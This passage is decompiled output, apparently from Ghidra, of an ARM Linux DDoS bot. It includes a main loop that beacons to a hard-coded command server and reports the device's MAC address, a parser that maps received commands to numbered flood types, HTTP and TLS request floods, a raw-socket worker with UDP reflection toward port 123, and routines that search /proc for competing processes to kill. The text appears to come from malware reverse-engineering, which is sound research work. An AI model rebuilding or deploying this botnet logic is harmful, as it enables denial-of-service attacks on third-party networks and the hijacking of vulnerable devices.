        if ((int)(iVar9 - (local_14a4 + (uint)bVar16)) < 0 ==
            (SBORROW4(iVar9,local_14a4) != SBORROW4(iVar9 - local_14a4,(uint)bVar16))) break;
        iVar9 = rand_r(&local_1490);
        __aeabi_idivmod(iVar9,6);
        uVar15 = *(undefined4 *)(iVar5 + extraout_r1_08 * 4 + 0x30);
        iVar9 = rand_r(&local_1490);
        __aeabi_idivmod(iVar9,5);
        snprintf(acStack_1028,0x1000,(char *)(DAT_00012398 + 0x122e8),piVar13 + 0x42,piVar13 + 2,
                 uVar15,*(undefined4 *)(iVar5 + extraout_r1_09 * 4 + 0x4c));
        sVar4 = strlen(acStack_1028);
        send(iVar2,acStack_1028,sVar4,0x4000);
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
LAB_00011d10:
      close(iVar2);
    }
    if (iVar12 == 0xc) {
      uVar14 = 0;
      iVar3 = DAT_00012370 + 0x11f6c;
      iVar5 = DAT_00012374 + 0x11f70;
      pcVar7 = (char *)(DAT_00012378 + 0x11f74);
      do {
        uVar17 = ms();
        iVar9 = (int)((ulonglong)uVar17 >> 0x20);
        bVar16 = (uint)uVar17 < local_14a8;
        if ((int)(iVar9 - (local_14a4 + (uint)bVar16)) < 0 ==
            (SBORROW4(iVar9,local_14a4) != SBORROW4(iVar9 - local_14a4,(uint)bVar16))) break;
        iVar9 = iVar5;
        if ((uVar14 & 1) != 0) {
          iVar9 = iVar3;
        }
        snprintf(acStack_1028,0x1000,pcVar7,iVar9,piVar13 + 2);
        sVar4 = strlen(acStack_1028);
        uVar14 = uVar14 + 1;
        send(iVar2,acStack_1028,sVar4,0x4000);
      } while (uVar14 != 10);
      goto LAB_00011d10;
    }
    if (iVar12 == 0x16) {
      iVar3 = 3;
      piVar10 = (int *)(DAT_0001237c + 0x11ffc);
      do {
        uVar17 = ms();
        iVar5 = (int)((ulonglong)uVar17 >> 0x20);
        bVar16 = (uint)uVar17 < local_14a8;
        if ((int)(iVar5 - (local_14a4 + (uint)bVar16)) < 0 ==
            (SBORROW4(iVar5,local_14a4) != SBORROW4(iVar5 - local_14a4,(uint)bVar16))) break;
        piVar11 = piVar10;
        if ((char)piVar13[2] != '\0') {
          piVar11 = piVar13 + 2;
        }
        sVar4 = build_clienthello(local_1428,piVar11);
        send(iVar2,local_1428,sVar4,0x4000);
        iVar5 = rand_r(&local_1490);
        iVar9 = rand_r(&local_1490);
        __aeabi_idivmod(iVar9,6);
        snprintf(acStack_1028,0x1000,(char *)(DAT_00012384 + 0x12060),piVar13 + 0x42,iVar5,
                 piVar13 + 2,*(undefined4 *)(DAT_00012380 + extraout_r1_02 * 4 + 0x1208c));
        sVar4 = strlen(acStack_1028);
        send(iVar2,acStack_1028,sVar4,0x4000);
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
    }
    else {
      if (iVar12 != 0x14) {
        if (iVar12 != 0x12) goto LAB_00011f38;
        iVar3 = rand_r(&local_1490);
        __aeabi_idivmod(iVar3,700);
        pcVar7 = local_1428;
        for (iVar3 = 0; iVar3 < extraout_r1_05 + 200; iVar3 = iVar3 + 1) {
          iVar5 = rand_r(&local_1490);
          __aeabi_idivmod(iVar5,0x5e);
          *pcVar7 = extraout_r1 + ' ';
          pcVar7 = pcVar7 + 1;
        }
        iVar3 = 8;
        iVar5 = DAT_00012390 + 0x121d8;
        pcVar7 = (char *)(DAT_00012394 + 0x121dc);
        auStack_1360[extraout_r1_05] = 0;
        do {
          uVar17 = ms();
          iVar9 = (int)((ulonglong)uVar17 >> 0x20);
          bVar16 = (uint)uVar17 < local_14a8;
          if ((int)(iVar9 - (local_14a4 + (uint)bVar16)) < 0 ==
              (SBORROW4(iVar9,local_14a4) != SBORROW4(iVar9 - local_14a4,(uint)bVar16))) break;
          iVar9 = rand_r(&local_1490);
          __aeabi_idivmod(iVar9,6);
          uVar15 = *(undefined4 *)(iVar5 + extraout_r1_06 * 4 + 0x30);
          iVar8 = rand_r(&local_1490);
          pcVar18 = local_1428;
          iVar9 = extraout_r1_05 + 200;
          __aeabi_idivmod(iVar8,5);
          snprintf(acStack_1028,0x1000,pcVar7,piVar13 + 0x42,piVar13 + 2,uVar15,
                   *(undefined4 *)(iVar5 + extraout_r1_07 * 4 + 0x4c),iVar9,pcVar18);
          sVar4 = strlen(acStack_1028);
          send(iVar2,acStack_1028,sVar4,0x4000);
          iVar3 = iVar3 + -1;
        } while (iVar3 != 0);
        goto LAB_00011d10;
      }
      iVar3 = 0x40;
      iVar5 = DAT_00012388 + 0x120e0;
      do {
        uVar17 = ms();
        iVar9 = (int)((ulonglong)uVar17 >> 0x20);
        bVar16 = (uint)uVar17 < local_14a8;
        if ((int)(iVar9 - (local_14a4 + (uint)bVar16)) < 0 ==
            (SBORROW4(iVar9,local_14a4) != SBORROW4(iVar9 - local_14a4,(uint)bVar16))) break;
        iVar9 = rand_r(&local_1490);
        iVar8 = rand_r(&local_1490);
        __aeabi_idivmod(iVar8,6);
        uVar15 = *(undefined4 *)(iVar5 + extraout_r1_03 * 4 + 0x30);
        iVar8 = rand_r(&local_1490);
        __aeabi_idivmod(iVar8,5);
        snprintf(acStack_1028,0x1000,(char *)(DAT_0001238c + 0x12128),piVar13 + 0x42,iVar9,
                 piVar13 + 2,uVar15,*(undefined4 *)(iVar5 + extraout_r1_04 * 4 + 0x4c));
        sVar4 = strlen(acStack_1028);
        send(iVar2,acStack_1028,sVar4,0x4000);
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
    }
LAB_00011d58:
    rst_close(iVar2);
  } while( true );
}

// Function: main_bot.part.0 @ 0001239c

void main_bot_part_0(void)

{
  uint uVar1;
  int iVar2;
  void *__arg;
  size_t sVar3;
  ssize_t sVar4;
  char *pcVar5;
  uint *puVar6;
  int iVar7;
  int extraout_r1;
  uint uVar8;
  char *__delim;
  char *__needle;
  char *pcVar9;
  byte *pbVar10;
  char cVar11;
  char *pcVar12;
  char **ppcVar13;
  ulonglong uVar14;
  char *local_a6c;
  undefined4 local_a68;
  undefined4 uStack_a64;
  undefined4 uStack_a60;
  undefined4 uStack_a5c;
  sockaddr local_a58;
  byte local_a48 [23];
  undefined1 local_a31;
  char *local_a30 [4];
  char *local_a20;
  int aiStack_9d0 [32];
  char acStack_950 [319];
  undefined1 local_811;
  pthread_t local_810 [4];
  byte local_7fe;
  byte local_7fd;
  byte local_7fc;
  byte local_7fb;
  byte local_7fa;
  byte local_7f9;
  
  uVar1 = __time64(0);
  srand(uVar1);
  iVar2 = rand();
  __aeabi_idivmod(iVar2,0x28);
  stamp();
  printf((char *)(DAT_00013008 + 0x123d8),extraout_r1 + 5U);
  sleep(extraout_r1 + 5U);
  signal(0xd,(__sighandler_t)0x1);
  __delim = (char *)(DAT_0001300c + 0x123f8);
  do {
    __arg = (void *)socket(2,1,0);
    if (-1 < (int)__arg) {
      memset(&local_a58,0,0x10);
      local_a58.sa_family = 2;
      local_a58.sa_data._0_2_ = htons((uint16_t)DAT_00013010);
      pcVar12 = (char *)(DAT_00013014 + 0x1244c);
      local_a58.sa_data._2_4_ = inet_addr(pcVar12);
      if (local_a58.sa_data._2_4_ == 0xffffffff) {
        local_a58.sa_data._2_4_ = resolve(pcVar12);
      }
      iVar2 = connect((int)__arg,&local_a58,0x10);
      if (-1 < iVar2) {
        iVar2 = socket(2,2,0);
        if (iVar2 < 0) {
          strcpy(acStack_950,(char *)(DAT_00013018 + 0x124c0));
        }
        else {
          strcpy((char *)local_810,(char *)(DAT_00013050 + 0x127d0));
          iVar7 = ioctl(iVar2,DAT_00013054,local_810);
          if (iVar7 < 0) {
            strcpy((char *)local_810,(char *)(DAT_00013058 + 0x127f8));
            iVar7 = ioctl(iVar2,DAT_00013054,local_810);
            if (-1 < iVar7) goto LAB_0001282c;
            strcpy(acStack_950,(char *)(DAT_0001305c + 0x12820));
          }
          else {
LAB_0001282c:
            sprintf(acStack_950,(char *)(DAT_00013060 + 0x12860),(uint)local_7fe,(uint)local_7fd,
                    (uint)local_7fc,(uint)local_7fb,(uint)local_7fa,(uint)local_7f9);
          }
          close(iVar2);
        }
        snprintf((char *)local_810,0x30,(char *)(DAT_0001301c + 0x124d0),acStack_950);
        sVar3 = strlen((char *)local_810);
        send((int)__arg,local_810,sVar3,0);
        sVar4 = recv((int)__arg,local_810,0x3f,0);
        if (0 < sVar4) {
          *(undefined1 *)((int)local_810 + sVar4) = 0;
          uVar14 = strtoull((char *)local_810,(char **)0x0,10);
          __aeabi_uldivmod(DAT_00013024 ^ (uint)uVar14,(int)(uVar14 >> 0x20),DAT_00013020,0);
          snprintf(acStack_950,0x20,(char *)(DAT_00013028 + 0x12568));
          sVar3 = strlen(acStack_950);
          send((int)__arg,acStack_950,sVar3,0);
          sVar4 = recv((int)__arg,aiStack_9d0,3,0);
          if ((sVar4 == 3) &&
             (iVar2 = strncmp((char *)aiStack_9d0,(char *)(DAT_0001302c + 0x125b0),2), iVar2 == 0))
          {
            stamp();
            puts((char *)(DAT_00013030 + 0x125cc));
            iVar2 = pthread_create(local_810,(pthread_attr_t *)0x0,
                                   (__start_routine *)(DAT_00013034 + 0x125dc),__arg);
            if (iVar2 == 0) {
              pthread_detach(local_810[0]);
            }
            while( true ) {
              do {
                memset(aiStack_9d0,0,0x80);
                aiStack_9d0[(uint)__arg >> 5] = 1 << ((uint)__arg & 0x1f);
                local_a68 = 1;
                uStack_a64 = 0;
                uStack_a60 = 0;
                uStack_a5c = 0;
                iVar2 = __select_time64((int)__arg + 1,aiStack_9d0,0,0,&local_a68);
              } while (iVar2 < 1);
              sVar4 = recv((int)__arg,local_810,DAT_00013038,0);
              if (sVar4 < 1) break;
              *(undefined1 *)((int)local_810 + sVar4) = 0;
              local_a6c = (char *)0x0;
              pcVar12 = strtok_r((char *)local_810,(char *)(DAT_0001303c + 0x126bc),&local_a6c);
              __needle = (char *)(DAT_00013040 + 0x126d0);
              while (pcVar12 != (char *)0x0) {
                pcVar5 = strstr(pcVar12,__needle);
                if ((pcVar5 != (char *)0x0) ||
                   (pcVar5 = strstr(pcVar12,(char *)(DAT_00013044 + 0x12700)), pcVar5 != (char *)0x0
                   )) {
                  pcVar5 = (char *)atoi(pcVar5 + 5);
                }
                pcVar12 = strtok(pcVar12,(char *)(DAT_00013048 + 0x12724));
                iVar2 = 0;
                ppcVar13 = local_a30;
                while( true ) {
                  pcVar9 = pcVar12;
                  if (pcVar12 != (char *)0x0) {
                    pcVar9 = (char *)0x1;
                  }
                  if (0x16 < iVar2) {
                    pcVar9 = (char *)0x0;
                  }
                  if (pcVar9 == (char *)0x0) break;
                  *ppcVar13 = pcVar12;
                  iVar2 = iVar2 + 1;
                  pcVar12 = strtok((char *)0x0,__delim);
                  ppcVar13 = ppcVar13 + 1;
                }
                if (1 < iVar2) {
                  strncpy((char *)local_a48,local_a30[0],0x17);
                  local_a31 = 0;
                  pbVar10 = local_a48;
                  while( true ) {
                    if (*pbVar10 == 0) break;
                    iVar7 = tolower((uint)*pbVar10);
                    *pbVar10 = (byte)iVar7;
                    pbVar10 = pbVar10 + 1;
                  }
                  puVar6 = (uint *)calloc(1,0x1dc);
                  if (puVar6 != (uint *)0x0) {
                    pcVar12 = (char *)(DAT_0001304c + 0x1279c);
                    puVar6[0x74] = (uint)pcVar5;
                    puVar6[0x72] = 0;
                    iVar7 = strcmp((char *)local_a48,pcVar12);
                    pcVar12 = local_a30[1];
                    if (iVar7 == 0) {
                      if (iVar2 != 2) {
                        *puVar6 = 8;
                        uVar1 = resolve(local_a30[1]);
                        puVar6[1] = uVar1;
                        strncpy((char *)(puVar6 + 2),pcVar12,0xff);
                        pcVar12 = local_a30[2];
LAB_000128bc:
                        uVar1 = atoi(pcVar12);
                        puVar6[0x73] = uVar1;
LAB_000128c4:
                        if ((puVar6[1] != 0) && (0 < (int)puVar6[0x73])) {
                          if ((int)DAT_00013064 < (int)puVar6[0x73]) {
                            puVar6[0x73] = DAT_00013064;
                          }
                          uVar1 = *puVar6;
                          if ((int)puVar6[0x72] < 1) {
                            if (uVar1 != 8) {
                              uVar8 = DAT_00013068;
                              if (uVar1 != 0xc) {
                                uVar8 = 0x50;
                              }
                              puVar6[0x72] = uVar8;
                              goto LAB_00012910;
                            }
LAB_0001291c:
                            if (uVar1 - 1 < 8) {
                              cVar11 = *(char *)(DAT_0001306c + (uVar1 - 1) + 0x1296c);
                            }
                            else {
                              cVar11 = '\0';
                            }
                          }
                          else {
LAB_00012910:
                            if ((uVar1 & 0xfffffffd) != 0) goto LAB_0001291c;
                            cVar11 = '\x01';
                          }
                          iVar2 = sysconf(0x54);
                          if (iVar2 < 1) {
                            iVar2 = 1;
                          }
                          if (cVar11 != '\0') {
                            uVar1 = iVar2 * 0x20;
                            if (0xbf < (int)uVar1) {
                              uVar1 = 0xc0;
                            }
                            puVar6[0x75] = uVar1;
                          }
                          uVar1 = *puVar6;
                          if (uVar1 == 9) {
                            uVar1 = iVar2 * 0x96;
                            if (999 < (int)uVar1) {
                              uVar1 = 1000;
                            }
LAB_00012980:
                            if ((int)uVar1 < 300) {
                              uVar1 = 300;
                            }
LAB_00012da0:
                            puVar6[0x75] = uVar1;
                          }
                          else {
                            if (uVar1 == 10) {
                              uVar1 = iVar2 * 200;
                              if ((int)DAT_000130e4 <= iVar2 * 200) {
                                uVar1 = DAT_000130e4;
                              }
                              if ((int)uVar1 < 400) {
                                uVar1 = 400;
                              }
                              goto LAB_00012da0;
                            }
                            if (uVar1 == 0xb) {
                              uVar1 = iVar2 * 6;
                              if (0x2f < (int)uVar1) {
                                uVar1 = 0x30;
                              }
                              if ((int)uVar1 < 0xc) {
                                uVar1 = 0xc;
                              }
                              goto LAB_00012da0;
                            }
                            if (2 < uVar1 - 0xf) {
                              if (uVar1 == 0x14) {
                                uVar1 = iVar2 * 300;
                                if ((int)DAT_000130e8 <= iVar2 * 300) {
                                  uVar1 = DAT_000130e8;
                                }
                                if ((int)uVar1 < 800) {
                                  uVar1 = 800;
                                }
                              }
                              else {
                                if (uVar1 == 0xc) {
                                  uVar1 = iVar2 * 100;
                                  if (0x4af < (int)uVar1) {
                                    uVar1 = 0x4b0;
                                  }
                                  goto LAB_00012980;
                                }
                                if (uVar1 != 0x12) goto LAB_00012d08;
                                uVar1 = iVar2 * 200;
                                if ((int)DAT_000130ec <= iVar2 * 200) {
                                  uVar1 = DAT_000130ec;
                                }
                                if ((int)uVar1 < 600) {
                                  uVar1 = 600;
                                }
                              }
                              goto LAB_00012da0;
                            }
                            uVar8 = iVar2 * 0x96;
                            if (1999 < (int)uVar8) {
                              uVar8 = 2000;
                            }
                            if ((int)uVar8 < 500) {
                              uVar8 = 500;
                            }
                            puVar6[0x75] = uVar8;
LAB_00012d08:
                            if (uVar1 == 0xd) {
                              uVar1 = iVar2 * 8;
                              if (0x3f < (int)uVar1) {
                                uVar1 = 0x40;
                              }
                              puVar6[0x75] = uVar1;
                            }
                            else if (uVar1 == 0x16) {
                              uVar1 = iVar2 * 700;
                              if ((int)DAT_000130e8 <= iVar2 * 700) {
                                uVar1 = DAT_000130e8;
                              }
                              if ((int)uVar1 < 0x4b0) {
                                uVar1 = 0x4b0;
                              }
                              goto LAB_00012da0;
                            }
                          }
                          uVar1 = __time64(0);
                          puVar6[0x76] = uVar1 ^ (uint)puVar6;
                          stamp();
                          printf((char *)(DAT_000130d8 + 0x12d4c),DAT_000130d4 + 0x12d44,puVar6 + 2,
                                 puVar6[0x72],puVar6[0x73]);
                          iVar2 = spawn(DAT_000130dc + 0x12d60,puVar6);
                          if (iVar2 == 0) goto LAB_00012d68;
                        }
                      }
                    }
                    else {
                      iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013070 + 0x1299c));
                      if (iVar7 == 0) {
                        if (iVar2 != 2) {
                          uVar1 = 0xf;
LAB_00012f10:
                          pcVar12 = (char *)(DAT_00013104 + 0x12f24);
                          *puVar6 = uVar1;
                          iVar2 = strcmp((char *)local_a48,pcVar12);
                          uVar1 = DAT_0001310c;
                          if (iVar2 != 0) {
                            uVar1 = 0x50;
                          }
                          strncpy(acStack_950,local_a30[1],DAT_00013108);
                          local_811 = 0;
                          pcVar5 = strstr(acStack_950,(char *)(DAT_00013110 + 0x12f5c));
                          pcVar12 = acStack_950;
                          if (pcVar5 != (char *)0x0) {
                            pcVar12 = pcVar5 + 3;
                          }
                          pcVar5 = strchr(pcVar12,0x2f);
                          puVar6[0x72] = uVar1;
                          if (pcVar5 == (char *)0x0) {
                            strcpy((char *)(puVar6 + 0x42),(char *)(DAT_00013094 + 0x12a90));
                          }
                          else {
                            strncpy((char *)(puVar6 + 0x42),pcVar5,0xbf);
                            *(undefined1 *)((int)puVar6 + 0x1c7) = 0;
                            *pcVar5 = '\0';
                          }
                          pcVar5 = strrchr(pcVar12,0x3a);
                          if (pcVar5 != (char *)0x0) {
                            *pcVar5 = '\0';
                            uVar8 = atoi(pcVar5 + 1);
                            if (0 < (int)uVar8) {
                              uVar1 = uVar8;
                            }
                            puVar6[0x72] = uVar1;
                          }
                          strncpy((char *)(puVar6 + 2),pcVar12,0xff);
                          *(undefined1 *)((int)puVar6 + 0x107) = 0;
                          uVar1 = resolve(puVar6 + 2);
                          puVar6[1] = uVar1;
                          pcVar12 = local_a30[2];
                          goto LAB_000128bc;
                        }
                      }
                      else {
                        iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013074 + 0x129b4));
                        if (iVar7 == 0) {
                          if (iVar2 != 2) {
                            uVar1 = 0x10;
                            goto LAB_00012f10;
                          }
                        }
                        else {
                          iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013078 + 0x129cc));
                          if (((((iVar7 == 0) ||
                                (iVar7 = strcmp((char *)local_a48,(char *)(DAT_0001307c + 0x129e4)),
                                iVar7 == 0)) ||
                               (iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013080 + 0x129fc)),
                               iVar7 == 0)) ||
                              ((iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013084 + 0x12a14)),
                               iVar7 == 0 ||
                               (iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013088 + 0x12a2c)),
                               iVar7 == 0)))) ||
                             (iVar7 = strcmp((char *)local_a48,(char *)(DAT_0001308c + 0x12a44)),
                             iVar7 == 0)) {
                            if (iVar2 != 2) {
                              iVar2 = strcmp((char *)local_a48,(char *)(DAT_000130f0 + 0x12e9c));
                              if (iVar2 == 0) {
                                uVar1 = 0x11;
                              }
                              else {
                                iVar2 = strcmp((char *)local_a48,(char *)(DAT_000130f4 + 0x12eb8));
                                if ((iVar2 == 0) ||
                                   (iVar2 = strcmp((char *)local_a48,
                                                   (char *)(DAT_000130f8 + 0x12ed0)), iVar2 == 0)) {
                                  uVar1 = 0x14;
                                }
                                else {
                                  iVar2 = strcmp((char *)local_a48,(char *)(DAT_000130fc + 0x12ee8))
                                  ;
                                  if (iVar2 == 0) {
                                    uVar1 = 0x15;
                                  }
                                  else {
                                    iVar2 = strcmp((char *)local_a48,
                                                   (char *)(DAT_00013100 + 0x12f04));
                                    if (iVar2 == 0) {
                                      uVar1 = 0x16;
                                    }
                                    else {
                                      uVar1 = 0x12;
                                    }
                                  }
                                }
                              }
                              goto LAB_00012f10;
                            }
                          }
                          else {
                            iVar7 = strcmp((char *)local_a48,(char *)(DAT_00013090 + 0x12a5c));
                            pcVar12 = local_a30[1];
                            if (iVar7 == 0) {
                              if (4 < iVar2) {
                                *puVar6 = 7;
                                strncpy((char *)(puVar6 + 2),local_a30[1],0xff);
                                uVar1 = resolve(pcVar12);
                                puVar6[1] = uVar1;
                                uVar1 = atoi(local_a30[2]);
                                pcVar12 = local_a30[3];
                                puVar6[0x72] = uVar1;
                                pcVar5 = strchr(local_a30[3],0x2f);
                                if (pcVar5 != (char *)0x0) {
                                  pcVar12 = local_a20;
                                }
                                goto LAB_000128bc;
                              }
                            }
                            else if (3 < iVar2) {
                              strncpy((char *)(puVar6 + 2),local_a30[1],0xff);
                              uVar1 = resolve(pcVar12);
                              puVar6[1] = uVar1;
                              uVar1 = atoi(local_a30[2]);
                              puVar6[0x72] = uVar1;
                              uVar1 = atoi(local_a30[3]);
                              pcVar12 = (char *)(DAT_00013098 + 0x12b2c);
                              puVar6[0x73] = uVar1;
                              iVar2 = strcmp((char *)local_a48,pcVar12);
                              if (iVar2 == 0) {
                                *puVar6 = 0;
                              }
                              else {
                                iVar2 = strcmp((char *)local_a48,(char *)(DAT_0001309c + 0x12b50));
                                if (iVar2 == 0) {
                                  uVar1 = 1;
                                }
                                else {
                                  iVar2 = strcmp((char *)local_a48,(char *)(DAT_000130a0 + 0x12b6c))
                                  ;
                                  if (iVar2 == 0) {
                                    uVar1 = 2;
                                  }
                                  else {
                                    iVar2 = strcmp((char *)local_a48,
                                                   (char *)(DAT_000130a4 + 0x12b88));
                                    if (iVar2 == 0) {
                                      uVar1 = 3;
                                    }
                                    else {
                                      iVar2 = strcmp((char *)local_a48,
                                                     (char *)(DAT_000130a8 + 0x12ba4));
                                      if (iVar2 == 0) {
                                        uVar1 = 4;
                                      }
                                      else {
                                        iVar2 = strcmp((char *)local_a48,
                                                       (char *)(DAT_000130ac + 0x12bc0));
                                        if (iVar2 == 0) {
                                          uVar1 = 5;
                                        }
                                        else {
                                          iVar2 = strcmp((char *)local_a48,
                                                         (char *)(DAT_000130b0 + 0x12bdc));
                                          if ((iVar2 == 0) ||
                                             (iVar2 = strcmp((char *)local_a48,
                                                             (char *)(DAT_000130b4 + 0x12bf4)),
                                             iVar2 == 0)) {
                                            uVar1 = 6;
                                          }
                                          else {
                                            iVar2 = strcmp((char *)local_a48,
                                                           (char *)(DAT_000130b8 + 0x12c18));
                                            if (iVar2 == 0) {
                                              uVar1 = 9;
                                            }
                                            else {
                                              iVar2 = strcmp((char *)local_a48,
                                                             (char *)(DAT_000130bc + 0x12c34));
                                              if (iVar2 == 0) {
                                                uVar1 = 10;
                                              }
                                              else {
                                                iVar2 = strcmp((char *)local_a48,
                                                               (char *)(DAT_000130c0 + 0x12c50));
                                                if (iVar2 == 0) {
                                                  uVar1 = 0xb;
                                                }
                                                else {
                                                  iVar2 = strcmp((char *)local_a48,
                                                                 (char *)(DAT_000130c4 + 0x12c6c));
                                                  if (iVar2 == 0) {
                                                    uVar1 = 0xe;
                                                  }
                                                  else {
                                                    iVar2 = strcmp((char *)local_a48,
                                                                   (char *)(DAT_000130c8 + 0x12c88))
                                                    ;
                                                    if (iVar2 == 0) {
                                                      uVar1 = 0xc;
                                                    }
                                                    else {
                                                      iVar2 = strcmp((char *)local_a48,
                                                                     (char *)(DAT_000130cc + 0x12ca4
                                                                             ));
                                                      if (iVar2 == 0) {
                                                        uVar1 = 0x13;
                                                      }
                                                      else {
                                                        iVar2 = strcmp((char *)local_a48,
                                                                       (char *)(DAT_000130d0 +
                                                                               0x12cc0));
                                                        if (iVar2 != 0) goto LAB_00012a70;
                                                        uVar1 = 0xd;
                                                      }
                                                    }
                                                  }
                                                }
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                                *puVar6 = uVar1;
                              }
                              goto LAB_000128c4;
                            }
                          }
                        }
                      }
                    }
LAB_00012a70:
                    free(puVar6);
                  }
                }
LAB_00012d68:
                pcVar12 = strtok_r((char *)0x0,(char *)(DAT_000130e0 + 0x12d78),&local_a6c);
              }
            }
          }
        }
      }
      close((int)__arg);
    }
    sleep(5);
  } while( true );
}

// Function: matches_any.part.0 @ 00013114

undefined4 matches_any_part_0(char *param_1,int param_2)

{
  char *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(param_2 + -4);
  do {
    puVar2 = puVar2 + 1;
    if ((char *)*puVar2 == (char *)0x0) {
      return 0;
    }
    pcVar1 = strstr(param_1,(char *)*puVar2);
  } while (pcVar1 == (char *)0x0);
  return 1;
}

// Function: should_kill.part.0 @ 0001314c

undefined4 should_kill_part_0(undefined4 param_1,char *param_2)

{
  ssize_t sVar1;
  FILE *__stream;
  size_t sVar2;
  char *pcVar3;
  int iVar4;
  char *pcVar5;
  int iVar6;
  char acStack_a18 [512];
  char local_818 [2048];
  
  snprintf(acStack_a18,0x200,(char *)(DAT_000132e8 + 0x13168),param_1);
  sVar1 = readlink(acStack_a18,local_818,DAT_000132ec);
  if (0 < sVar1) {
    local_818[sVar1] = '\0';
    if ((param_2 != (char *)0x0) && (iVar6 = strcmp(local_818,param_2), iVar6 == 0)) {
      return 0;
    }
    iVar6 = DAT_000132f8;
    iVar4 = matches_any_part_0(local_818,DAT_000132f8 + 0x1320c);
    if (iVar4 != 0) {
      return 1;
    }
    iVar6 = matches_any_part_0(local_818,iVar6 + 0x13234);
    if (iVar6 != 0) {
      return 1;
    }
  }
  snprintf(acStack_a18,0x200,(char *)(DAT_000132f0 + 0x131a4),param_1);
  __stream = fopen64(acStack_a18,(char *)(DAT_000132f4 + 0x131bc));
  if (__stream != (FILE *)0x0) {
    sVar2 = fread_unlocked(local_818,1,DAT_000132ec,__stream);
    fclose(__stream);
    if (0 < (int)sVar2) {
      iVar6 = 0;
      local_818[sVar2] = '\0';
      pcVar3 = local_818;
      while (pcVar5 = pcVar3, iVar6 < (int)(sVar2 - 1)) {
        iVar6 = iVar6 + 1;
        pcVar3 = pcVar5 + 1;
        if (*pcVar5 == '\0') {
          *pcVar5 = ' ';
        }
      }
      if ((param_2 == (char *)0x0) || (pcVar3 = strstr(local_818,param_2), pcVar3 == (char *)0x0)) {
        iVar6 = DAT_000132fc;
        iVar4 = matches_any_part_0(local_818,DAT_000132fc + 0x132b0);
        if (iVar4 != 0) {
          return 1;
        }
        iVar6 = matches_any_part_0(local_818,iVar6 + 0x132d8);
        if (iVar6 != 0) {
          return 1;
        }
        return 0;
      }
    }
  }
  return 0;
}

// Function: is_bad_process.part.0 @ 00013300

undefined4 is_bad_process_part_0(char *param_1)

{
  char *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(DAT_00013340 + 0x13360);
  do {
    if ((char *)*puVar2 == (char *)0x0) {
      return 0;
    }
    pcVar1 = strstr(param_1,(char *)*puVar2);
    puVar2 = puVar2 + 1;
  } while (pcVar1 == (char *)0x0);
  return 1;
}

// Function: csum.constprop.0 @ 00013344

uint csum_constprop_0(ushort *param_1)

{
  ushort *puVar1;
  uint uVar3;
  ushort *puVar2;
  
  uVar3 = 0;
  puVar1 = param_1;
  do {
    puVar2 = puVar1 + 1;
    uVar3 = uVar3 + *puVar1;
    puVar1 = puVar2;
  } while (puVar2 != param_1 + 10);
  uVar3 = (uVar3 & 0xffff) + (uVar3 >> 0x10);
  return ~(uVar3 + (uVar3 >> 0x10)) & 0xffff;
}

// Function: raw_worker @ 0001337c

undefined4 raw_worker(undefined4 *param_1)

{
  longlong lVar1;
  uint16_t uVar2;
  undefined2 uVar3;
  int __fd;
  int iVar4;
  undefined1 *__buf;
  int iVar5;
  undefined4 uVar6;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  uint uVar7;
  uint *puVar8;
  int iVar9;
  void *pvVar10;
  uint uVar11;
  bool bVar12;
  undefined8 uVar13;
  uint local_54;
  int local_50;
  uint local_40;
  undefined4 local_3c;
  sockaddr local_38;
  
  puVar8 = (uint *)*param_1;
  uVar11 = *puVar8;
  local_40 = DAT_00013860 * param_1[1] ^ puVar8[0x76];
  uVar7 = uVar11;
  if ((uVar11 != 8) && (uVar7 = puVar8[0x74], (int)uVar7 < 1)) {
    if (uVar11 == 3) {
      uVar7 = 1;
    }
    else {
      uVar7 = 0x5c0;
    }
  }
  lVar1 = ms();
  lVar1 = (longlong)(int)puVar8[0x73] * 1000 + lVar1;
  set_affinity(param_1[1]);
  __fd = socket(2,3,0xff);
  local_54 = (uint)lVar1;
  local_50 = (int)((ulonglong)lVar1 >> 0x20);
  if (__fd < 0) {
    __fd = socket(2,2,0);
    if (__fd < 0) goto LAB_0001341c;
    memset(&local_38,0,0x10);
    local_38.sa_family = 2;
    if (*puVar8 == 8) {
      uVar2 = 0x7b;
    }
    else {
      uVar2 = (uint16_t)puVar8[0x72];
    }
    uVar2 = htons(uVar2);
    iVar5 = DAT_0001386c;
    local_38.sa_data._0_2_ = uVar2;
    if (*puVar8 == 8) {
      iVar9 = 0;
      do {
        iVar9 = iVar9 + 1;
      } while (*(int *)(DAT_00013864 + 0x134ec + iVar9 * 4) != 0);
      pvVar10 = (void *)(DAT_00013868 + 0x134e4);
      while( true ) {
        uVar13 = ms();
        iVar4 = (int)((ulonglong)uVar13 >> 0x20);
        bVar12 = (uint)uVar13 < local_54;
        if ((int)(iVar4 - (local_50 + (uint)bVar12)) < 0 ==
            (SBORROW4(iVar4,local_50) != SBORROW4(iVar4 - local_50,(uint)bVar12))) break;
        iVar4 = rand_r(&local_40);
        __aeabi_idivmod(iVar4,iVar9);
        local_38.sa_data._2_4_ = resolve(*(undefined4 *)(iVar5 + extraout_r1 * 4 + 0x13510));
        sendto(__fd,pvVar10,8,0,&local_38,0x10);
      }
    }
    else {
      local_38.sa_data._2_4_ = puVar8[1];
      while( true ) {
        uVar13 = ms();
        iVar5 = (int)((ulonglong)uVar13 >> 0x20);
        bVar12 = (uint)uVar13 < local_54;
        if ((int)(iVar5 - (local_50 + (uint)bVar12)) < 0 ==
            (SBORROW4(iVar5,local_50) != SBORROW4(iVar5 - local_50,(uint)bVar12))) break;
        local_3c = CONCAT31(local_3c._1_3_,0x78);
        sendto(__fd,&local_3c,1,0,&local_38,0x10);
      }
    }
  }
  else {
    local_3c = 1;
    setsockopt(__fd,0,3,&local_3c,4);
    local_38.sa_family = 0;
    local_38.sa_data[0] = -0x80;
    local_38.sa_data[1] = '\0';
    setsockopt(__fd,1,7,&local_38,4);
